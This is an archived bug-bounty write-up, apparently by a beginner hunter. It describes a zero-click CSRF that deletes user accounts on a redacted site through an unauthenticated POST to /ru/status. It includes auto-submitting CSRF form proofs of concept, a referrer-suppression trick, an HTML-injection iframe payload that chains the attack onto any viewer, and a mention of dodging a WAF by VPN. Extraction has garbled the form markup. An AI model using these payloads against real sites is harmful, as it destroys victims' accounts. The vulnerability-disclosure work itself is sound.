# CSRF Attack — 0 click account delete - 1st write-up

- **Source URL:** https://medium.com/@bug_vs_me/csrf-attack-0-click-account-delete-1st-write-up-3d67b267b931?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20250321180741/https://medium.com/@bug_vs_me/csrf-attack-0-click-account-delete-1st-write-up-3d67b267b931
- **Fetched:** 2026-12-11
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/397 (id 397)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
I am Deepak, Started bug bounty 5–6 months ago, I am noob in this field correct me if you found something wrong in this post.

So I was hunting bugs on a Program and I have both **Admin** and **User** accounts, so can able to full functionality of web applications,

So, I am trying to find CSRF on requests (Admin account) like:-

1.Delete a user

2.Add a user

3.Delete a file 

4.Upgrade a user

But, all required an Auth token, so I tried to fuzz endpoints and got blocked by WAF then I use VPN, Russia and continue my testing, after connecting to the VPN I saw a **popup saying:**-

*Are you a citizen of the Russia?*

If user clicks on **YES**, our application shows another popup your data will be deleted, we don’t allow Russian users.

And I capture that end request and the request be linked,

```
POST /ru/status/
Host: xyz.com
Cookies: blah-blah
```
`Status=yes`
So No Auth token used in this POST request,

I immediately created Poc and host that CSRF html poc into my web server

POC:-

```
<html>
  <body>
  <script>history.pushState('', '', '/')</script>
    <form action="
      <input type="hidden" name="status" value="yes" />
      <input type="submit" value="Submit request" />
    </form>
  </body>
</html>
```
[https://xyz.com/ru/status](https://xyz.com/ru/status)" method="POST">
but, because of blocked by CORS policy Post request can’t be send Post request and got this msg:-

So i tried to check this request on burp repeater which is send from my server and after reviewing i just tried to remove refer header and Post request was successful, so to do this manually i added this:-

`<meta name=”referrer” content=”never”>`
**Still user need to first click on my link and hen click submit button , result in low impact, so i tried to make this fully automatic 0 interaction required**

i added a script

```
<script>
 window.onload = function(){
 var input = document.getElementById(‘clickButton’);
 input.form.submit();
}
</script>
```
So this this script will submit form on page load,

New and final Poc:-

```
<html>
 <body>
 <script>
 window.onload = function(){
 var input = document.getElementById('clickButton');
 input.form.submit();
}
</script>
 <script>history.pushState('', '', '/')</script>
 <form action="
 <input type="hidden" name="status" value="yes" />
 <meta name="referrer" content="never">
 <input id="clickButton" type="submit" value="Submit request" />
 </form>
 </body>
</html>
```
[https://xyz.com/ru/status](https://xyz.com/ru/status)" method="POST">
so I found html injection ( No xss there ),

so i chain it with \<iframe> tag

web application is like community we can post their and in body i found that i can able to host \<iframe> and \<img tag

\<img tag work good with get based CSRF so i didn’t used this here

so in my post body i injected

`"></span></td><iframe src="https://mywebhost/poc.html" >`
**So now if anyone just surfing web paged and my post arrived \<iframe> tag will execute and first send get request to my server to get poc.html then send a post request to “**[https://xyz.com/ru/status](https://xyz.com/ru/status)**" with pre loaded form in poc.html in return and victim account will be deleted permanently without any warning or user interaction**

Thank you

Twitter:- [https://twitter.com/bug\_vs\_me](https://twitter.com/bug_vs_me)
